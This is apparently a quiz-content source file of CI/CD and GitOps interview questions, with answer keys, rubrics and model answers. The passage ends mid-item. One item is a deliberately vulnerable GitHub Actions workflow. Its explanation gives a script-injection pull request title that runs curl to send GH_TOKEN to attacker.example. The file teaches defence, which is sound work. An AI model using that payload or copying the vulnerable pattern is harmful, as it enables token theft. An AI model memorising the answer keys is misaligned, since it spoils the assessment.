import { code, defineQuestions } from '@/content/define'

/**
 * Part 7E: delivery pipelines, GitOps, cloud architecture, provider literacy and Terraform in practice.
 * Every workflow, policy, plan and log below is constructed for the question; nothing here was run, and no
 * cloud account was used. Cloud facts come from the providers' documentation as read on 2026-12-14.
 */
export default defineQuestions('infrastructure', 'delivery-cloud', [
  {
    id: 'infra-delivery-012',
    tags: ['github-actions', 'ci-cd-security', 'script-injection', 'pull-request-target', 'supply-chain'],
    difficulty: 'advanced',
    format: 'identify-bug',
    interaction: 'line-select',
    title: 'A triage workflow for pull requests from forks',
    prompt:
      'A public repository accepts pull requests from forks. A maintainer wrote the workflow below so that every pull request gets labels and a lint report as a comment. The `pull_request_target` trigger is intentional: commenting on a fork\'s pull request needs a token with `pull-requests: write`, which a plain `pull_request` workflow from a fork does not get. The workflow, its action reference and its commit SHA are constructed for this question.\n\nSelect **every line that, as written, introduces a security defect**. Lines that are safe, or only dangerous because of another line, should not be selected.',
    snippet: {
      language: 'yaml',
      code: code`
        name: triage
        on:
          pull_request_target:
            types: [opened, edited, synchronize]
        permissions:
          contents: read
          pull-requests: write
        jobs:
          triage:
            runs-on: ubuntu-latest
            timeout-minutes: 10
            steps:
              - uses: actions/checkout@9f2c41d07e3b58a6c1d4e8f0b7a29c35d6e1f804 # v5.0.0
                with:
                  ref: \${{ github.event.pull_request.head.sha }}
              - name: Lint the change
                run: make lint > lint-report.md
              - name: Log the pull request
                run: echo "Triage of '\${{ github.event.pull_request.title }}' at \${{ github.event.pull_request.head.sha }}"
              - uses: example-labeler/auto-label@v2
                with:
                  token: \${{ secrets.LABELER_TOKEN }}
              - name: Report
                run: gh pr comment "$PR_NUMBER" --body-file lint-report.md
                env:
                  GH_TOKEN: \${{ github.token }}
                  PR_NUMBER: \${{ github.event.pull_request.number }}
      `,
    },
    answer: [15, 19, 20],
    lineNotes: {
      '3': 'The trigger is a deliberate choice here, and GitHub documents it for exactly this kind of labelling and commenting. It becomes dangerous only when the workflow fetches and runs the contributor\'s code, which is line 15.',
      '7': 'Commenting needs this permission, and every other permission is `none` because one was listed. This is the least privilege the job needs.',
      '13': 'Pinned to a full 40-character commit SHA with the version in a comment: the recommended form.',
      '17': 'This step runs whatever line 15 fetched. The defect is the fetch: GitHub\'s guidance is that workflows with this trigger must not check out untrusted code. Linting the contributor\'s code belongs in a separate, unprivileged `pull_request` workflow.',
      '22': 'Passing a secret as an action input is the normal way to give an action a credential. The risk on this step is which code receives it, decided on line 20.',
      '24': 'The pull request number reaches the shell through an environment variable, so no expression is pasted into the script. The number is an integer GitHub assigns, not text an outsider writes.',
    },
    explanation:
      'Three lines introduce defects.\n\n- **Line 15** checks out the pull request\'s head commit inside a `pull_request_target` workflow. That workflow runs in the context of the base repository with a write-capable token, and `actions/checkout` persists that token for later Git commands by default (`persist-credentials: true`). Line 17 then runs `make lint`, so a fork can put any command in its Makefile and run it with those privileges. GitHub\'s secure-use reference says workflows that use this trigger must not explicitly check out untrusted code.\n- **Line 19** pastes `github.event.pull_request.title` into a shell script. Expressions are substituted before the shell runs, so a title such as `x"; curl https://attacker.example -d "$GH_TOKEN` becomes shell code. The title is untrusted input, and the `edited` type lets an attacker change it after review. Pass it through an environment variable (`env: TITLE: ...` and `echo "$TITLE"`) instead.\n- **Line 20** runs a third-party action by the tag `v2`, which can be moved or deleted and recreated if the action\'s repository is compromised. That code receives `LABELER_TOKEN`. Pin it to a full commit SHA, or lock workflow dependencies if the repository uses GitHub\'s lockfile.\n\nThe head SHA on line 19 is not the problem: it is a hexadecimal commit ID. The problem on that line is the title.',
    productionImplications:
      'Privileged triggers (`pull_request_target`, `workflow_run`, `issue_comment`) are where most real repository takeovers through CI start, because they combine outsider input with write tokens and secrets. Keep them small: label, comment, read metadata, never build. Lint and test contributor code in `pull_request` workflows, which get a read-only token and no secrets for forks. Review every `${{ }}` inside a `run:` block as a potential injection, pin third-party actions, and treat the workflow files themselves as security-sensitive code with required review.',
    misconceptions: [
      {
        claim: 'A workflow is safe as long as it does not reference any secrets.',
        correction: 'The `GITHUB_TOKEN` is itself a credential, and in `pull_request_target` it can have write access. `actions/checkout` also persists it by default for later Git commands, where code run by a later step can read it.',
      },
      {
        claim: 'Expressions inside `run:` are passed to the shell as quoted arguments.',
        correction: 'They are substituted into the script text before the shell starts, so quotes in the value become shell syntax. An intermediate environment variable keeps the value as data.',
      },
    ],
    modelAnswer:
      'Three lines. Line 15 checks out the fork\'s head commit in a pull_request_target workflow, and line 17 then runs its Makefile with a write token in the workspace, so a contributor can run anything with our privileges; I would remove the ref here and lint in a separate pull_request workflow. Line 19 pastes the pull request title, which anyone can edit, straight into a shell script: classic script injection, fixed by passing it through an environment variable. Line 20 runs a third-party action by a movable tag and hands it a token, so I would pin it to a commit SHA. The trigger, the permissions and the way the number reaches gh on line 24 are fine.',
    followUps: [
      {
        prompt: 'The maintainers still want the lint result of the contributor\'s code posted as a comment. How do you get it there without running fork code in a privileged workflow?',
        difficulty: 'advanced',
        keyPoints: [
          'Run the lint in a pull_request workflow, which has no secrets and a read-only token for forks',
          'Upload the report as an artifact; a separate privileged workflow downloads it and posts it',
          'Treat the artifact as untrusted data: never execute it, never paste it into a script, limit its size',
          'Keep the privileged workflow\'s permissions to pull-requests: write only',
        ],
        modelAnswer:
          'I split it in two. The pull_request workflow checks out the fork, runs the lint and uploads the report as an artifact; it has a read-only token and no secrets, so running untrusted code there costs nothing. A second, privileged workflow triggered on completion downloads the artifact and posts it as a comment with pull-requests: write and nothing else. The report is data written by an outsider, so it is passed as a file to gh, never interpolated into a script, and its size is capped.',
      },
    ],
    prerequisites: ['GitHub Actions workflow syntax', 'Shell quoting', 'GITHUB_TOKEN permissions'],
    versions: [{ tech: 'GitHub Actions', range: 'documentation as of 2026-12-14' }],
    references: [
      { title: 'GitHub Docs: Secure use reference', url: 'https://docs.github.com/en/actions/reference/security/secure-use', kind: 'official' },
      { title: 'GitHub Docs: Script injections', url: 'https://docs.github.com/en/actions/concepts/security/script-injections', kind: 'official' },
      { title: 'GitHub Docs: Events that trigger workflows (pull_request_target)', url: 'https://docs.github.com/en/actions/writing-workflows/choosing-when-your-workflow-runs/events-that-trigger-workflows', kind: 'official' },
      { title: 'GitHub Docs: Workflow syntax for GitHub Actions (permissions)', url: 'https://docs.github.com/en/actions/writing-workflows/workflow-syntax-for-github-actions', kind: 'official' },
    ],
    estimatedSeconds: 180,
    review: {
      status: 'reviewed',
      method: 'docs',
      on: '2026-12-14',
      by: 'second-model',
      checks: ['key', 'explanation', 'references', 'claims'],
      fingerprint: 'db5216951b0df05f',
      limitations:
        "Part 7E. Second-model review in two rounds against fetched GitHub Actions, AWS, Google Cloud, Azure, Terraform, Argo CD and Flux docs (where Flux pages disagree, no default is asserted); arithmetic and line numbers recomputed; prices illustrative and labelled. Round 2 re-checked each round-1 correction at its source. No human review.",
    },
  },
  {
    id: 'infra-delivery-013',
    tags: ['build-once', 'artifact-promotion', 'pipeline-review', 'flaky-tests', 'expand-contract'],
    difficulty: 'advanced',
    format: 'case-study',
    interaction: 'open',
    title: 'Reviewing a pipeline that "has always worked"',
    prompt:
      'The `orders` service is deployed by the GitHub Actions workflow below, constructed for this question. The team says it has always worked, but last month a release that passed staging failed in production, and a rollback of the same release did not help because the database had already changed.\n\nReview the workflow as you would in a design review. List your findings in order of risk, the change you would make for each, and what the pipeline should guarantee once it is fixed.',
    exhibits: [
      {
        id: 'workflow',
        kind: 'code',
        language: 'yaml',
        title: '.github/workflows/release.yml (constructed)',
        code: code`
          on:
            push:
              branches: [main]
            workflow_dispatch:
          jobs:
            build-and-test:
              runs-on: ubuntu-latest
              steps:
                - uses: actions/checkout@v5
                - run: ./gradlew build -x test
                - run: for i in 1 2 3; do ./gradlew test && break; done
                - run: docker build -t registry.example.com/orders:latest .
                - run: docker push registry.example.com/orders:latest
            deploy-staging:
              needs: build-and-test
              runs-on: ubuntu-latest
              steps:
                - uses: actions/checkout@v5
                - run: docker build -t registry.example.com/orders:staging . && docker push registry.example.com/orders:staging
                - run: kubectl --context staging set image deploy/orders orders=registry.example.com/orders:staging
            deploy-production:
              if: github.event_name == 'workflow_dispatch'
              runs-on: ubuntu-latest
              env:
                AWS_ACCESS_KEY_ID: \${{ secrets.PROD_AWS_KEY_ID }}
                AWS_SECRET_ACCESS_KEY: \${{ secrets.PROD_AWS_SECRET }}
              steps:
                - uses: actions/checkout@v5
                - run: ./gradlew flywayMigrate -Penv=prod   # V42 renames customer.surname to family_name
                - run: kubectl --context prod set image deploy/orders orders=registry.example.com/orders:latest
        `,
      },
    ],
    rubric: [
      { id: 'build-once', text: 'Identifies that each environment gets a different build (latest, a staging rebuild, whatever latest is at dispatch time) and proposes one build per commit, tested and promoted by digest', weight: 3, level: 'must' },
      { id: 'test-the-artifact', text: 'Notes that tests run against the source tree rather than the image that ships, and that the loop retries the whole suite blindly; proposes testing the built image and quarantining flaky tests with an owner', weight: 2, level: 'must' },
      { id: 'migration-coupling', text: 'Explains why the rollback failed: a breaking rename applied in the same step as the code, with no compatible previous version; proposes expand and contract across releases and migrations as their own gated step', weight: 3, level: 'must' },
      { id: 'prod-gating', text: 'Notes that production does not depend on staging or on tests (no needs), can be dispatched from any ref and deploys a mutable tag; proposes needs, a protected environment with reviewers and branch rules, and deploying the promoted digest', weight: 2, level: 'must' },
      { id: 'credentials', text: 'Replaces long-lived production cloud keys with OIDC federation scoped to the production environment, and sets least-privilege permissions for GITHUB_TOKEN', weight: 2, level: 'senior' },
      { id: 'supply-chain', text: 'Pins actions to commit SHAs (or a workflow lockfile) and adds timeouts and a concurrency group so two deployments cannot run at once', weight: 1, level: 'senior' },
      { id: 'rollback-criteria', text: 'Defines rollback criteria in advance (error rate, latency, a business signal over a window) and verifies the deployment after it, rather than treating kubectl success as success', weight: 2, level: 'staff' },
      { id: 'prioritise', text: 'Orders findings by blast radius and sequences the fixes so the team can ship safely during the change', weight: 1, level: 'staff' },
    ],
    redFlags: [
      'Accepts the per-environment rebuild because the commit is the same',
      'Proposes more retries or continue-on-error to make the pipeline green',
      'Treats a rollback of the image as enough to undo a schema rename',
      'Keeps deploying the latest tag to production',
      'Moves the production keys to another secret store but keeps them long-lived and unscoped',
    ],
    explanation:
      'The workflow fails the three guarantees a delivery pipeline exists to give.\n\n**What is tested is not what ships.** `build-and-test` runs the tests on the source tree, then builds `latest`. Staging gets a second build tagged `staging`. Production, started by hand later, deploys whatever `latest` points to at that moment, which may come from a newer push. Three builds of possibly different inputs means staging can pass while production runs something else. The fix is one image per commit, tested as an image, pushed once and promoted by digest (`registry.example.com/orders@sha256:...`), with only configuration differing per environment.\n\n**The gates do not gate.** The retry loop reruns the entire suite up to three times and stops at the first pass, so a test that fails intermittently, or a real race, goes green. `deploy-production` has no `needs`, so a dispatch deploys without staging having passed, and from any branch. Flaky tests belong in quarantine with an owner and a deadline; production needs `needs: deploy-staging`, a protected environment with required reviewers and branch rules, and a concurrency group.\n\n**Rollback was impossible by design.** V42 renames a column in the same step that deploys code reading the new name. The previous image reads `surname`, which no longer exists, so rolling the image back fails. Expand and contract (add, dual-write, backfill, switch reads, remove later) keeps the previous version compatible at every step; the destructive step ships in a later release.\n\nSecondary findings: long-lived production keys as repository secrets (use OIDC federation scoped to the production environment), unpinned actions, no `permissions` block, no timeouts, and no definition of success after `kubectl set image` returns.',
    productionImplications:
      'Most pipelines that "always worked" fail this way: the defects only show when two pushes overlap, a dependency changes between builds, a test is flaky, or a migration is not reversible. Fixing them also improves audit: a production deployment then names one digest, one commit, one approved run and one reviewer. Expect pushback on build-once from teams that bake configuration into images; moving configuration to deploy time is part of the work, not a side issue.',
    misconceptions: [
      {
        claim: 'Rebuilding from the same commit gives the same image.',
        correction: 'Floating base images, dependency ranges and build-time downloads make each build a new artifact. Only promoting the tested digest guarantees sameness.',
      },
      {
        claim: 'Retrying a failing test until it passes removes noise without hiding anything.',
        correction: 'It hides intermittent real failures, such as races and timeouts, as well as broken tests. Quarantine the known flaky test and keep the rest of the suite strict.',
      },
      {
        claim: 'If a release breaks, rolling back the image restores the previous state.',
        correction: 'It restores the code, not the schema or the data. A breaking migration applied with the release must be undone separately, if it can be undone at all.',
      },
    ],
    modelAnswer:
      'The biggest problem is that each environment gets a different build: tests run on source, staging rebuilds, and production deploys whatever latest is when someone clicks dispatch. I would build one image per commit, test that image, push it once and promote the digest. Second, the rollback failed because V42 renames a column in the same step as the code, so the previous image cannot run; renames go through expand and contract over several releases, and migrations become their own gated step. Third, the gates are soft: the loop retries the suite until it passes, and production has no needs, can run from any branch and has no protected environment. I would quarantine flaky tests with an owner, chain production after staging, require reviewers and serialise deployments. Then the hygiene: OIDC instead of long-lived production keys, least-privilege permissions, pinned actions and timeouts. Afterwards the pipeline should guarantee that production runs exactly the digest that passed the tests and staging, that only approved runs from main reach it, and that every release can be rolled back because the schema stays compatible.',
    followUps: [
      {
        prompt: 'The team asks how to know, within minutes of a production deploy, whether to roll back. What do you define, and where does it run?',
        difficulty: 'advanced',
        keyPoints: [
          'Rollback criteria agreed before the deploy: error rate, latency percentiles and a business signal, compared with the previous version or a baseline window',
          'A verification step after the rollout that watches those signals for a fixed window and fails the run if they trip',
          'A canary or partial rollout so the comparison happens on a small share of traffic',
          'A rollback path that has been exercised, which the schema discipline makes possible',
        ],
        modelAnswer:
          'Before the deploy I write down the criteria: for example, 5xx rate above twice the baseline, p99 latency above the SLO threshold, or order completion rate dropping, each over a ten-minute window. After the rollout, a verification job reads those metrics and fails the run if one trips, which triggers the rollback. Better still, a canary sends a small share of traffic to the new version first, so the comparison is between two versions running at the same time. None of this helps unless rollback works, which is why the migration discipline comes first.',
      },
      {
        prompt: 'How would the same review read if the team used a Jenkinsfile instead of GitHub Actions? Name what changes and what does not.',
        difficulty: 'advanced',
        keyPoints: [
          'The principles are identical: build once, test the artifact, promote by digest, gate production, serialise deployments',
          'Jenkins expresses them with stages, when conditions, an input step for approval and disableConcurrentBuilds',
          'Credentials come from the Jenkins credentials store through credentials(); the controller and agents become part of the attack surface',
          'Plugins and shared libraries need the same pinning discipline as actions',
        ],
        modelAnswer:
          'The findings are the same because they are about delivery, not about the tool. In a declarative Jenkinsfile I would still build once and pass the digest between stages, use a when condition so only main deploys, an input step or an external approval before production, and disableConcurrentBuilds to serialise deployments. Credentials come from the credentials store through credentials(), which avoids printing them but still gives every step access, so I would scope them per stage. And because Jenkins is self-hosted, the controller, the agents and the plugins are part of what I have to patch and pin.',
      },
    ],
    prerequisites: ['Container images and digests', 'Expand and contract migrations', 'GitHub Actions jobs and needs'],
    versions: [],
    references: [
      { title: 'Continuous Delivery (Humble, Farley)', kind: 'book', locator: 'Chapter 5, Anatomy of the Deployment Pipeline: only build your binaries once' },
      { title: 'Kubernetes documentation: Images (image digests)', url: 'https://kubernetes.io/docs/concepts/containers/images/', kind: 'official' },
      { title: 'Martin Fowler: Eradicating Non-Determinism in Tests', url: 'https://martinfowler.com/articles/nonDeterminism.html', kind: 'article' },
      { title: 'Martin Fowler: ParallelChange (expand and contract)', url: 'https://martinfowler.com/bliki/ParallelChange.html', kind: 'article' },
      { title: 'GitHub Docs: Workflow syntax for GitHub Actions (needs, environment, concurrency)', url: 'https://docs.github.com/en/actions/writing-workflows/workflow-syntax-for-github-actions', kind: 'official' },
      { title: 'GitHub Docs: Configuring OpenID Connect in Amazon Web Services', url: 'https://docs.github.com/en/actions/security-for-github-actions/security-hardening-your-deployments/configuring-openid-connect-in-amazon-web-services', kind: 'official' },
      { title: 'Jenkins User Documentation: Pipeline Syntax', url: 'https://www.jenkins.io/doc/book/pipeline/syntax/', kind: 'official' },
    ],
    estimatedSeconds: 600,
    review: {
      status: 'reviewed',
      method: 'docs',
      on: '2026-12-14',
      by: 'second-model',
      checks: ['rubric', 'explanation', 'references', 'claims'],
      fingerprint: 'e6935029a3326e9c',
      limitations:
        "Part 7E. Second-model review in two rounds against fetched GitHub Actions, AWS, Google Cloud, Azure, Terraform, Argo CD and Flux docs (where Flux pages disagree, no default is asserted); arithmetic and line numbers recomputed; prices illustrative and labelled. Round 2 re-checked each round-1 correction at its source. No human review.",
    },
  },
  {
    id: 'infra-delivery-014',
    tags: ['flaky-tests', 'test-quarantine', 'pipeline-gates', 'continuous-integration'],
    difficulty: 'intermediate',
    format: 'logs-metrics',
    interaction: 'single',
    title: 'One test that fails now and then on main',
    prompt:
      'The table summarises the last 20 runs of the `main` branch pipeline of a payments service. The data is constructed for this question. Every failure came from the same integration test, and each of those runs passed when re-run without any code change. Releases are blocked whenever `main` is red.\n\nWhat should the team do?',
    exhibits: [
      {
        id: 'history',
        kind: 'table',
        title: 'Last 20 main-branch runs (constructed)',
        columns: ['Test', 'Failures in 20 runs', 'Passed on re-run', 'Note'],
        rows: [
          ['PaymentRetryIT.retriesAfterGatewayTimeout', 4, '4 of 4', 'fails with "expected 2 attempts, saw 1" after a fixed 500 ms sleep'],
          ['All other 1,212 tests', 0, 'n/a', ''],
        ],
        caption: 'Failures cluster in runs where the shared runner was busy.',
      },
    ],
    options: [
      {
        id: 'quarantine',
        text: 'Move that test to a non-gating quarantine job with a named owner and a deadline, keep every other test gating, and fix the timing assumption.',
        rationale:
          'Correct. The evidence points at one non-deterministic test, probably a fixed sleep racing a busy runner. Quarantine keeps the suite strict and trusted while the test is fixed, and the owner and deadline stop quarantine from becoming a graveyard. Until it is fixed, the retry path it covers has no gating test, which is a known, temporary risk.',
      },
      {
        id: 'retry-suite',
        text: 'Wrap the test step in a retry of up to three attempts, so that an intermittent failure no longer blocks releases while the rest stays unchanged.',
        rationale:
          'A retry of the whole step also retries every other test, so a real intermittent failure (a race, a timeout bug) anywhere in the suite now passes on the second attempt. It also teaches the team that red means "try again".',
      },
      {
        id: 'continue',
        text: 'Mark the test job `continue-on-error: true` until the test is repaired, and announce in the team channel that failures there can be ignored.',
        rationale:
          'This turns off gating for all 1,213 tests, not just the flaky one. A regression in any test would reach production while the flag is set.',
      },
      {
        id: 'delete',
        text: 'Delete the test, since a test that fails without a code change is giving no information about the code.',
        rationale:
          'The test covers the retry behaviour of a payments path, which matters. A non-deterministic test is a broken test to repair, not evidence that the behaviour does not need testing.',
      },
      {
        id: 'longer-sleep',
        text: 'Raise the fixed sleep in that test from 500 ms to 5 s, which leaves the busy runner more than enough time, and keep it gating.',
        rationale:
          'This may lower the failure rate but keeps the same race, adds seconds to every run and leaves the cause unexamined. Waiting on a condition with a timeout, or controlling the clock, is the fix; while it is being written, quarantine is the safe state.',
      },
    ],
    answer: 'quarantine',
    explanation:
      'A non-deterministic test does more damage than its own failures. Once developers learn that red sometimes means nothing, they stop reading failures, and a real regression gets re-run until it passes. Martin Fowler calls such tests an infection that can ruin the whole suite, and recommends quarantining them, out of the deployment pipeline, with limits on how many and for how long, and then fixing them.\n\nHere the evidence is narrow: one test, failing only under load, with a fixed 500 ms sleep and an assertion on a count. That is a timing assumption, so the fix is to wait for the condition (or to control time in the test) instead of sleeping. Quarantine keeps the rest of the suite as a strict gate while the fix is made.\n\nBlind retries and `continue-on-error` both widen the problem from one test to the whole suite. Deleting removes coverage of a behaviour that matters. A longer sleep makes the race rarer and the pipeline slower without explaining it.',
    productionImplications:
      'Track flakiness as data: which tests failed and then passed on re-run, per week. Give quarantine a size limit and an owner, and make re-runs visible rather than silent. If the platform retries steps automatically, retry only the infrastructure step that is known to be flaky (a registry pull, for example), never the test command. The retry path of a payments client is exactly the kind of behaviour that breaks in production under load, so the quarantined test should be fixed within days, not months.',
    misconceptions: [
      {
        claim: 'Automatic retries are harmless because a real failure fails every time.',
        correction: 'Races, timeouts and ordering bugs are intermittent by nature. A retry policy hides precisely the failures that are hardest to find later.',
      },
      {
        claim: 'Quarantine means the test is abandoned.',
        correction: 'Quarantine is a holding area with an owner and a limit. The test still runs and is reported; it just does not block the pipeline until it is fixed.',
      },
    ],
    modelAnswer:
      'I would quarantine that one test: move it to a job that runs and reports but does not block, give it an owner and a deadline, and keep the other twelve hundred tests strict. The failure pattern, only under load and after a fixed sleep, says it is a timing assumption, so the fix is to wait for the condition instead of sleeping. What I would not do is retry the suite or set continue-on-error, because both stop gating every test to work around one.',
    followUps: [
      {
        prompt: 'How do you keep a quarantine from growing into a list nobody looks at?',
        difficulty: 'intermediate',
        keyPoints: [
          'A hard limit on the number of quarantined tests or on how long one may stay',
          'An owner and a ticket per test, visible on the team board',
          'A weekly report of quarantined tests and of tests that passed only on re-run',
          'Fixing or deleting with a decision, never silently',
        ],
        modelAnswer:
          'I cap it, for example at a handful of tests or a week each, and every entry has an owner and a ticket. A weekly report lists quarantined tests and any test that passed only on re-run, so new flakiness is seen early. When the limit is reached, fixing quarantined tests takes priority over new work, and a test leaves quarantine either fixed or deleted with a recorded reason.',
      },
    ],
    prerequisites: ['Continuous integration', 'Integration tests'],
    versions: [],
    references: [
      { title: 'Martin Fowler: Eradicating Non-Determinism in Tests', url: 'https://martinfowler.com/articles/nonDeterminism.html', kind: 'article' },
      { title: 'GitHub Docs: Workflow syntax for GitHub Actions (continue-on-error)', url: 'https://docs.github.com/en/actions/writing-workflows/workflow-syntax-for-github-actions', kind: 'official' },
    ],
    estimatedSeconds: 90,
    review: {
      status: 'reviewed',
      method: 'docs',
      on: '2026-12-14',
      by: 'second-model',
      checks: ['key', 'distractors', 'explanation', 'references', 'claims'],
      fingerprint: 'ae64037370542279',
      limitations:
        "Part 7E. Second-model review in two rounds against fetched GitHub Actions, AWS, Google Cloud, Azure, Terraform, Argo CD and Flux docs (where Flux pages disagree, no default is asserted); arithmetic and line numbers recomputed; prices illustrative and labelled. Round 2 re-checked each round-1 correction at its source. No human review.",
    },
  },
  {
    id: 'infra-delivery-015',
    tags: ['gitops', 'argo-cd', 'flux', 'drift', 'pull-based-deployment'],
    difficulty: 'intermediate',
    format: 'multiple-choice',
    interaction: 'multi',
    title: 'Pushing to a cluster or pulling from Git',
    prompt:
      'A team replaces a pipeline that runs `kubectl apply` against production with a GitOps setup: an agent inside the cluster watches a configuration repository and applies it. They are choosing between Argo CD and Flux, both with default settings unless a statement says otherwise.\n\nWhich statements are correct? Select all that apply.',
    options: [
      {
        id: 'no-cluster-creds',
        text: 'The CI system no longer needs credentials for the production cluster\'s API; it needs write access to the configuration repository and to the image registry.',
        rationale:
          'Correct. In the pull model the agent in the cluster fetches the desired state. Argo CD\'s documentation notes that with automated sync, pipelines only need to commit and push to Git and no longer need direct access to the Argo CD API server.',
      },
      {
        id: 'argo-selfheal',
        text: 'With Argo CD automated sync but without self-heal, a replica count changed by hand with `kubectl` shows as OutOfSync and is not reverted until a sync runs.',
        rationale:
          'Correct. Argo CD documents that changes made to the live cluster do not trigger automated sync by default; enabling self-heal makes it re-sync when the live state deviates from Git.',
      },
      {
        id: 'git-audit',
        text: 'The history of the configuration repository becomes the record of who changed the desired state, when, and with which review.',
        rationale:
          'Correct. Changes are commits, usually merged through reviewed pull requests, so the repository history answers "what was intended to run, and who approved it". It does not by itself record what actually ran, which the agent\'s sync status shows.',
      },
      {
        id: 'both-ignore-edits',
        text: 'Both Argo CD and Flux leave manual `kubectl` edits in place by default, and only report them as drift.',
        rationale:
          'Flux documents the opposite: changes made with `kubectl edit`, `patch` or `delete` are promptly reverted on the next reconciliation, unless reconciliation is suspended or the change is committed. Defaults differ between tools, which is worth checking before relying on either behaviour.',
      },
      {
        id: 'prune-default',
        text: 'With Argo CD automated sync at its defaults, deleting a manifest from Git deletes the corresponding resource from the cluster.',
        rationale:
          'Pruning is off by default: automated sync does not delete resources that disappear from Git until pruning is enabled. A removed Deployment keeps running.',
      },
      {
        id: 'repo-less-sensitive',
        text: 'Because the agent applies only what is in Git, write access to the configuration repository no longer needs the protection that cluster credentials had.',
        rationale:
          'Write access to the repository is now write access to production, one step removed. Branch protection, required review and restricted write access are the new deployment controls.',
      },
    ],
    answer: ['no-cluster-creds', 'argo-selfheal', 'git-audit'],
    explanation:
      'GitOps moves the deployment credential from the pipeline into the environment. The OpenGitOps principles describe the model: desired state is declarative, versioned and immutable in a source such as Git, **pulled automatically** by agents, and **continuously reconciled** against the actual state.\n\nConsequences worth knowing precisely:\n\n- **Credentials.** The pipeline builds, tests and commits; it no longer holds a token for the cluster API. The agent needs read access to the repository and the registry.\n- **Drift handling depends on the tool and its settings.** Argo CD with automated sync reports live changes as OutOfSync but reverts them only with self-heal enabled (it re-syncs after a short self-heal timeout). Flux\'s Kustomization reconciliation, which runs on the interval set in `.spec.interval`, reverts manual edits.\n- **Deletion is opt-in in Argo CD.** Without pruning, removing a manifest leaves the resource running.\n- **The repository becomes the control point.** Its history is the audit trail of intent, and its write access is production access.',
    productionImplications:
      'Decide the drift policy explicitly per application: self-heal for most workloads, an `ignoreDifferences` or equivalent for fields another controller owns (an autoscaler\'s replica count, for example). Turn on pruning deliberately and protect stateful resources from it. Protect the configuration repository like production: required reviews, restricted merge rights, signed commits if the organisation uses them. Emergency changes made with `kubectl` must be committed afterwards, or the agent will either revert them or report drift indefinitely.',
    misconceptions: [
      {
        claim: 'GitOps tools always revert manual changes immediately.',
        correction: 'It depends on the tool and its settings. Argo CD needs self-heal enabled; Flux reverts on its reconciliation interval; both can be suspended.',
      },
      {
        claim: 'Removing a file from Git removes the resource from the cluster.',
        correction: 'Only with pruning enabled. Argo CD\'s automated sync does not delete resources by default.',
      },
    ],
    modelAnswer:
      'Three are right. The pipeline stops holding cluster credentials, because the agent pulls; it only needs to push to the config repository and the registry. With Argo CD automated sync but no self-heal, a hand-made change is reported as OutOfSync and stays until something syncs. And the repository history becomes the audit trail of desired state. The others are wrong: Flux reverts kubectl edits by default, Argo CD does not prune unless you turn it on, and write access to the repository is now effectively production access, so it needs more protection, not less.',
    followUps: [
      {
        prompt: 'An autoscaler changes the replica count of a Deployment that Argo CD manages with self-heal. What happens, and how do you fix it?',
        difficulty: 'advanced',
        keyPoints: [
          'Two controllers fight over one field: the autoscaler scales, Argo CD restores the value from Git',
          'Remove replicas from the manifest, or tell the GitOps tool to ignore differences on that field',
          'Ownership of each field should belong to one controller',
        ],
        modelAnswer:
          'They fight: the autoscaler sets the replicas, Argo CD sees drift and puts back the number from Git, and the autoscaler scales again. The fix is to give the field one owner. I would remove replicas from the manifest so Git does not declare it, or configure the application to ignore differences on spec.replicas. The same rule applies to any field another controller manages.',
      },
    ],
    prerequisites: ['Kubernetes Deployments', 'CI/CD pipelines'],
    versions: [{ tech: 'Argo CD and Flux', range: 'stable documentation as of 2026-12-14' }],
    references: [
      { title: 'OpenGitOps: GitOps principles', url: 'https://opengitops.dev/', kind: 'spec' },
      { title: 'Argo CD documentation: Automated Sync Policy', url: 'https://argo-cd.readthedocs.io/en/stable/user-guide/auto_sync/', kind: 'official' },
      { title: 'Flux documentation: Core Concepts', url: 'https://fluxcd.io/flux/concepts/', kind: 'official' },
    ],
    estimatedSeconds: 120,
    review: {
      status: 'reviewed',
      method: 'docs',
      on: '2026-12-14',
      by: 'second-model',
      checks: ['key', 'distractors', 'explanation', 'references', 'claims'],
      fingerprint: '0470bad38c6bbfab',
      limitations:
        "Part 7E. Second-model review in two rounds against fetched GitHub Actions, AWS, Google Cloud, Azure, Terraform, Argo CD and Flux docs (where Flux pages disagree, no default is asserted); arithmetic and line numbers recomputed; prices illustrative and labelled. Round 2 re-checked each round-1 correction at its source. No human review.",
    },
  },
  {
    id: 'infra-delivery-016',
    tags: ['gitops', 'promotion', 'environments', 'image-digest', 'release-management'],
    difficulty: 'intermediate',
    format: 'order-steps',
    interaction: 'ordering',
    title: 'Promoting a release through environments with GitOps',
    prompt:
      'A team uses two repositories: the application repository, whose CI builds images, and a configuration repository with one directory per environment. An agent in each cluster (Argo CD or Flux) reconciles its environment\'s directory from the `main` branch. Production may only receive an image that has run and been verified in staging, and every change to an environment must be a reviewed commit.\n\nPut the steps for releasing one merged change in order.',
    items: [
      { id: 'build', text: 'CI builds one image from the merged commit, tests that image, pushes it and records its digest.' },
      { id: 'pr-staging', text: 'CI opens a pull request in the configuration repository that sets the staging image to that digest.' },
      { id: 'sync-staging', text: 'The pull request is merged, and the staging agent pulls the commit and applies it.' },
      { id: 'verify-staging', text: 'The staging application reports synced and healthy, and the smoke tests pass against it.' },
      { id: 'pr-prod', text: 'A pull request sets the production image to the same digest, and a reviewer approves and merges it.' },
      { id: 'sync-prod', text: 'The production agent applies the commit, and the team watches the rollback criteria; reverting this commit is the rollback.' },
    ],
    order: ['build', 'pr-staging', 'sync-staging', 'verify-staging', 'pr-prod', 'sync-prod'],
    explanation:
      'Every step after the build changes only Git, and every environment change is a reviewed commit that an agent pulls.\n\n1. **Build once.** The digest recorded here is the identity of the release. Everything later refers to it, never to a tag that can move.\n2. **Propose staging.** CI writes to the configuration repository, not to the cluster; it holds no cluster credentials.\n3. **Merge, then reconcile.** Nothing happens in staging until the commit is on `main`, which is what the agent watches.\n4. **Verify.** Synced only means the cluster matches Git; healthy and passing smoke tests mean the release works. Promotion waits for both.\n5. **Promote by the same digest.** Production gets the bytes staging verified. The approval on this pull request is the production gate and the audit record.\n6. **Reconcile and watch.** If the rollback criteria trip, reverting this commit returns production to the previous digest, provided nothing irreversible (a schema change, sent messages) shipped with it.',
    productionImplications:
      'Automating step 5 (a bot opens the production pull request after staging verification) keeps humans on approval rather than on copying digests. Tools such as Argo CD Image Updater or Flux image automation can write the commits, but the gate between environments should stay explicit. Keep environment differences (replicas, hostnames, limits) in each environment\'s directory and only the digest moving between them, so the promotion diff is one line that a reviewer can read.',
    misconceptions: [
      {
        claim: 'Promoting to production means building the image again from the release tag.',
        correction: 'A rebuild is a new artifact that staging never ran. Promotion copies the digest.',
      },
      {
        claim: 'Once the agent shows the application as synced, the release is verified.',
